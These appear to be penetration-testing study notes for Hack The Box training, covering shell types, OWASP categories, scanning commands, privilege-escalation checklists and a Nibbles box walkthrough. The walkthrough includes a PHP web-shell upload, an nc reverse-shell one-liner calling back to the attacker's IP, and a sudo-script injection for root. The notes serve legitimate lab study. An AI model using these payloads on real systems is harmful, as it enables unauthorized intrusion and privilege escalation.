
A `hypervisor` is software that allows us to create and run virtual machines (VMs). It will enable us to use our host computer (desktop or laptop) to run multiple VMs by virtually sharing memory and processing resources.  
VMs on a hypervisor run isolated from the primary operating system, which offers a layer of isolation and protection between our production network and vulnerable networks,

*As we complete boxes, labs, assessments, training courses, etc., we should be aggregating every payload, command, tip as we never know when one may come in handy. Having them accessible will increase our overall efficiency and productivity. Each HTB Academy Module has a cheat sheet of relevant commands showcased within the Module sections, which you can download and keep for future reference.*

*We should also maintain checklists, report templates for various assessment types, and build a findings/vulnerability database. This database can take the form of a spreadsheet or something more complex and include a finding title, description, impact, remediation advice, and references. Having these findings already written will save us considerable time and re-work during the reporting phase as the bulk of the findings will be written already and likely only require some customization to the target environment.*

## Common terms 

A shell may be obtained by exploiting a web application or network/service vulnerability or obtaining credentials and logging into the target host remotely. There are three main types of shell connections:

| **Shell Type**  | **Description**                                                                                                                                                                                                                                   |
| --------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `Reverse shell` | Initiates a connection back to a "listener" on our attack box.                                                                                                                                                                                    |
| `Bind shell`    | "Binds" to a specific port on the target host and waits for a connection from our attack box.                                                                                                                                                     |
| `Web shell`     | Runs operating system commands via the web browser, typically not interactive or semi-interactive. It can also be used to run single commands (i.e., leveraging a file upload vulnerability and uploading a `PHP` script to run a single command. |

OWASP Top 10 (2021) list consists of:

| Number | Category                                                                                                                   | Description                                                                                                                                                                                                                                                                                                               |
| ------ | -------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 1.     | [Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)                                           | Restrictions are not appropriately implemented to prevent users from accessing other users accounts, viewing sensitive data, accessing unauthorized functionality, modifying data, etc.                                                                                                                                   |
| 2.     | [Cryptographic Failures](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)                                         | Failures related to cryptography which often leads to sensitive data exposure or system compromise.                                                                                                                                                                                                                       |
| 3.     | [Injection](https://owasp.org/Top10/A03_2021-Injection/)                                                                   | User-supplied data is not validated, filtered, or sanitized by the application. Some examples of injections are SQL injection, command injection, LDAP injection, etc.                                                                                                                                                    |
| 4.     | [Insecure Design](https://owasp.org/Top10/A04_2021-Insecure_Design/)                                                       | These issues happen when the application is not designed with security in mind.                                                                                                                                                                                                                                           |
| 5.     | [Security Misconfiguration](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/)                                   | Missing appropriate security hardening across any part of the application stack, insecure default configurations, open cloud storage, verbose error messages which disclose too much information.                                                                                                                         |
| 6.     | [Vulnerable and Outdated Components](https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/)                 | Using components (both client-side and server-side) that are vulnerable, unsupported, or out of date.                                                                                                                                                                                                                     |
| 7.     | [Identification and Authentication Failures](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/) | Authentication-related attacks that target user's identity, authentication, and session management.                                                                                                                                                                                                                       |
| 8.     | [Software and Data Integrity Failures](https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/)             | Software and data integrity failures relate to code and infrastructure that does not protect against integrity violations. An example of this is where an application relies upon plugins, libraries, or modules from untrusted sources, repositories, and content delivery networks (CDNs).                              |
| 9.     | [Security Logging and Monitoring Failures](https://owasp.org/Top10/A09_2021-Security_Logging_and_Monitoring_Failures/)     | This category is to help detect, escalate, and respond to active breaches. Without logging and monitoring, breaches cannot be detected..                                                                                                                                                                                  |
| 10.    | [Server-Side Request Forgery](https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/)                    | SSRF flaws occur whenever a web application is fetching a remote resource without validating the user-supplied URL. It allows an attacker to coerce the application to send a crafted request to an unexpected destination, even when protected by a firewall, VPN, or another type of network access control list (ACL). |

| Command                                         | Purpose                                                                |
| ----------------------------------------------- | ---------------------------------------------------------------------- |
| `nmap <IP>`                                     | Scan the 1,000 most common TCP ports by default.                       |
| `nmap -sV -sC <IP>`                             | Identify service versions and run default scripts.                     |
| `nmap -p- <IP>`                                 | Scan all 65,535 TCP ports.                                             |
| `nmap -sV --script=banner <IP>`                 | Identify services and attempt to retrieve their banners.               |
| `nc -nv <IP> 21`                                | Connect to TCP port 21 to inspect the service banner.                  |
| `nmap --script smb-os-discovery.nse -p445 <IP>` | Gather operating-system information through SMB.                       |
| `smbclient -N -L \\\\<IP>`                      | List SMB shares without prompting for a password.                      |
| `locate -i citrix`                              | Search the local file-location database for paths containing `citrix`. |
| `onesixtyone -c dict.txt 10.129.42.254`         | onesixtyone : to bruteforce the community string                       |
For pentesting, SNMP can reveal information such as:

- Hostnames and operating-system details.
- Installed software and running processes.
- Network interfaces and routing information.
- Potentially sensitive information, depending on the configuration.

# Exploits 

|Command / Concept|Purpose|
|---|---|
|`searchsploit openssh 7.2`|Search the local Exploit-DB database for public exploits related to OpenSSH 7.2.|
|`msfconsole`|Open the Metasploit Framework.|
|`show options`|Display the settings required by the selected Metasploit module.|
|`back`|Exit the current Metasploit module.|
|`nc -lvnp 1234`|Start a Netcat listener on port 1234 for a reverse shell.|
|`-l`|Listen for incoming connections.|
|`-v`|Show connection details.|
|`-n`|Disable DNS lookups.|
|`-p 1234`|Specify port 1234.|
|`ip a`|Display network interfaces and IP addresses; look for `tun0` when using the HTB VPN.|
|`nc TARGET_IP 1234`|Connect to a bind shell listening on port 1234 of the target.|
|`python -c 'import pty; pty.spawn("/bin/bash")'`|Attempt to upgrade a basic Linux shell to a more interactive Bash terminal.|
|`stty raw -echo`|Configure your local terminal for interactive shell handling during the TTY upgrade process.|
|`fg`|Bring a suspended process back to the foreground.|
|`http://SERVER_IP:PORT/shell.php?cmd=id`|Example of sending the `id` command to a web shell through an HTTP parameter.|

Public exploits: After identifying services with Nmap, search for publicly known vulnerabilities and exploits that match the service and version. A matching version alone doesn't prove the target is vulnerable.

Metasploit Framework (MSF): A penetration-testing framework containing exploits, reconnaissance modules, vulnerability checks, and post-exploitation tools, including Meterpreter.

## 3. Shell types

|Shell type|How it works|Key characteristic|
|---|---|---|
|Reverse shell|Target connects back to your machine.|You listen; target connects to you.|
|Bind shell|Target listens on a port; you connect to it.|You connect to the target.|
|Web shell|Commands are sent through HTTP requests.|Uses the web server to execute commands.|
# Privilege Escalation

[[priveledge esc]]

[GTFOBins](https://gtfobins.github.io/) contains a list of commands and how they can be exploited through `sudo`
[LOLBAS](https://lolbas-project.github.io/#) also contains a list of Windows applications which we may be able to leverage to perform certain functions, like downloading files or executing commands in the context of a privileged user.

|Name|Link|
|---|---|
|HackTricks — Linux Privilege Escalation|[Open checklist](https://book.hacktricks.wiki/en/linux-hardening/linux-privilege-escalation-checklist.html?utm_source=chatgpt.com)|
|HackTricks — Windows Privilege Escalation|[Open checklist](https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html?utm_source=chatgpt.com)|
|PEASS-ng (LinPEAS / WinPEAS)|[GitHub](https://github.com/peass-ng/PEASS-ng?utm_source=chatgpt.com)|
|PayloadsAllTheThings — Linux Privilege Escalation|[Open checklist](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md?utm_source=chatgpt.com)|
|PayloadsAllTheThings — Windows Privilege Escalation|[Open checklist](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md?utm_source=chatgpt.com)|
|What you find|Why it matters|What to check|
|---|---|---|
|Write access to `authorized_keys`|If you can modify it for a user account, you may be able to add your public key and authenticate as that user, provided SSH permits it.|`/home/user/.ssh/authorized_keys`|
|Readable private SSH key|A user's private key may let you authenticate as that user.|`/home/user/.ssh/id_rsa`, `/root/.ssh/id_rsa`|
|Writable cron job or script|A privileged scheduled task might execute a script you can modify.|`/etc/crontab`, `/etc/cron.d/`|
|Exposed credentials|Passwords in configuration files or logs might grant access to another account.|`config.php`, logs, shell history|
|Password reuse|A discovered password might also work for a Linux user or SSH account.|Try only within your authorized lab|
|Sudo permissions|Some commands can be run with elevated privileges.|`sudo -l`|
|SUID binaries|Certain executables run with the privileges of their owner.|`find / -perm -4000 -type f 2>/dev/null`|
|Writable directories or files|A privileged process may use files you can modify.|Check ownership and permissions with `ls -la`|

## **Summary table**

| Step | Action                              | Which side?       | Purpose                             |
| ---- | ----------------------------------- | ----------------- | ----------------------------------- |
| 1    | `ssh-keygen`                        | Attacker          | Generate key pair                   |
| 2    | Keep private key                    | Attacker          | Used to prove identity              |
| 3    | Copy public key                     | Attacker → Target | Provide target with your public key |
| 4    | Add public key to `authorized_keys` | Target            | Allow that key to authenticate      |
| 5    | `ssh -i id_rsa user@TARGET_IP`      | Attacker          | Connect using private key           |


| **Method**             | **When to use**                                     | **Command**                                                                                   |
| ---------------------- | --------------------------------------------------- | --------------------------------------------------------------------------------------------- |
| **Python HTTP + wget** | Download a file to the target machine               | `python3 -m http.server 8000` on your machine, then `wget http://YOUR_IP:8000/file` on target |
| **Python HTTP + curl** | Alternative if `wget` is unavailable                | `curl http://YOUR_IP:8000/file -o file`                                                       |
| **SCP**                | Transfer files over SSH when you have credentials   | `scp file user@TARGET_IP:/tmp/file`                                                           |
| **Base64**             | When normal file transfer is blocked or unavailable | Encode locally, paste the string on target, then decode it                                    |
| **Validate transfer**  | Check file type and integrity                       | `file file` and `md5sum file`                                                                 |

|                                                                          |                                                                                                                                                              |
| ------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| [IppSec](https://www.youtube.com/channel/UCa6eh7gCkpPo5XXUDfygQQA)       | Provides an extremely in-depth walkthrough of every retired HTB box packed full of insight from his own experience, as well as videos on various techniques. |
| [VbScrub](https://www.youtube.com/channel/UCpoyhjwNIWZmsiKNKpsMAQQ)      | Provides HTB videos as well as videos on techniques, primarily focusing on Active Directory exploitation.                                                    |
| [STÖK](https://www.youtube.com/channel/UCQN2DsjnYH60SFBIA6IkNwg)         | Provides videos on various infosec related topics, mainly focusing on bug bounties and web application penetration testing.                                  |
| [LiveOverflow](https://www.youtube.com/channel/UClcE-kVhqyiHCcjYwcpfj9w) | Provides videos on a wide variety of technical infosec topics.                                                                                               |
|                                                                          | [0xdf hacks stuff](https://0xdf.gitlab.io/)                                                                                                                  |
https://academy.hackthebox.com/app/module/77/section/727
https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection

## Enumeration 

Here's the Nibbles box condensed into a reference table:

| Phase                    | Step                              | Command / Action                                                                                                                         | Result                                                                    |
| ------------------------ | --------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------- |
| **Enumeration**          | Quick port scan                   | `nmap -sV --open -oA nibbles_initial_scan <ip>`                                                                                          | Finds open ports 22 (SSH), 80 (HTTP)                                      |
|                          | Check nmap's default port list    | `nmap -v -oG -` (no target)                                                                                                              | Shows which 1000 ports get scanned                                        |
|                          | Full TCP scan (run in background) | `nmap -p- --open -oA nibbles_full_tcp_scan <ip>`                                                                                         | Confirms no hidden ports missed                                           |
|                          | Banner grab                       | `nc -nv <ip> 22` / `nc -nv <ip> 80`                                                                                                      | Confirms SSH/HTTP banners                                                 |
|                          | Script scan on known ports        | `nmap -sC -p 22,80 -oA nibbles_script_scan <ip>`                                                                                         | SSH host keys, HTTP title                                                 |
|                          | Web tech fingerprint              | `whatweb <ip>`                                                                                                                           | Apache version, basic info                                                |
|                          | View page source / curl root      | `curl http://<ip>`                                                                                                                       | Reveals `/nibbleblog/` comment hint                                       |
| **Web Footprinting**     | Fingerprint subdirectory          | `whatweb http://<ip>/nibbleblog`                                                                                                         | Identifies Nibbleblog CMS, PHP, jQuery                                    |
|                          | Directory brute-force             | `gobuster dir -u http://<ip>/nibbleblog/ --wordlist /usr/share/seclists/Discovery/Web-Content/common.txt`                                | Finds `/admin.php`, `/content`, `/themes`, `/README`                      |
|                          | Get version                       | `curl http://<ip>/nibbleblog/README`                                                                                                     | Confirms v4.0.3 (vulnerable to file upload exploit)                       |
|                          | Directory listing abuse           | Browse `/nibbleblog/content/private/`                                                                                                    | Find `users.xml`, `config.xml`                                            |
|                          | Pull user info                    | `curl -s http://<ip>/nibbleblog/content/private/users.xml \| xmllint --format -`                                                         | Confirms username `admin`, shows IP blacklist (brute-force locks you out) |
|                          | Pull config for clues             | `curl -s http://<ip>/nibbleblog/content/private/config.xml \| xmllint --format -`                                                        | Box name "Nibbles" → guess password = `nibbles`                           |
|                          | Login                             | Browse `/admin.php`, log in `admin:nibbles`                                                                                              | Admin panel access                                                        |
| **Initial Foothold**     | Find upload vector                | Admin → Plugins → "My image" plugin                                                                                                      | Upload PHP instead of image                                               |
|                          | Test RCE                          | Upload `<?php system('id'); ?>` as "image"                                                                                               | Confirms code exec                                                        |
|                          | Confirm upload location           | `curl http://<ip>/nibbleblog/content/private/plugins/my_image/image.php`                                                                 | Returns `uid=1001(nibbler)`                                               |
|                          | Get reverse shell                 | Replace payload with: `<?php system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc <YOUR_IP> <PORT> >/tmp/f"); ?>` → re-upload | Shell as `nibbler`                                                        |
|                          | Catch shell                       | `nc -lvnp <PORT>` (before triggering)                                                                                                    | Reverse shell lands                                                       |
|                          | Upgrade shell                     | `python3 -c 'import pty; pty.spawn("/bin/bash")'` (note: python2 missing on this box)                                                    | Fuller interactive TTY                                                    |
| **Privilege Escalation** | Loot home dir                     | `ls /home/nibbler` → `unzip personal.zip`                                                                                                | Finds `monitor.sh`                                                        |
|                          | Check sudo rights                 | `./LinEnum.sh` (serve via `python3 -m http.server`, `wget` on target)                                                                    | Shows `NOPASSWD: /home/nibbler/personal/stuff/monitor.sh` as root         |
|                          | Abuse writable script             | `echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc <YOUR_IP> <PORT> >/tmp/f' \| tee -a monitor.sh`                           | Appends reverse shell payload                                             |
|                          | Trigger as root                   | `sudo /home/nibbler/personal/stuff/monitor.sh`                                                                                           | Catch shell on listener → `uid=0(root)`                                   |
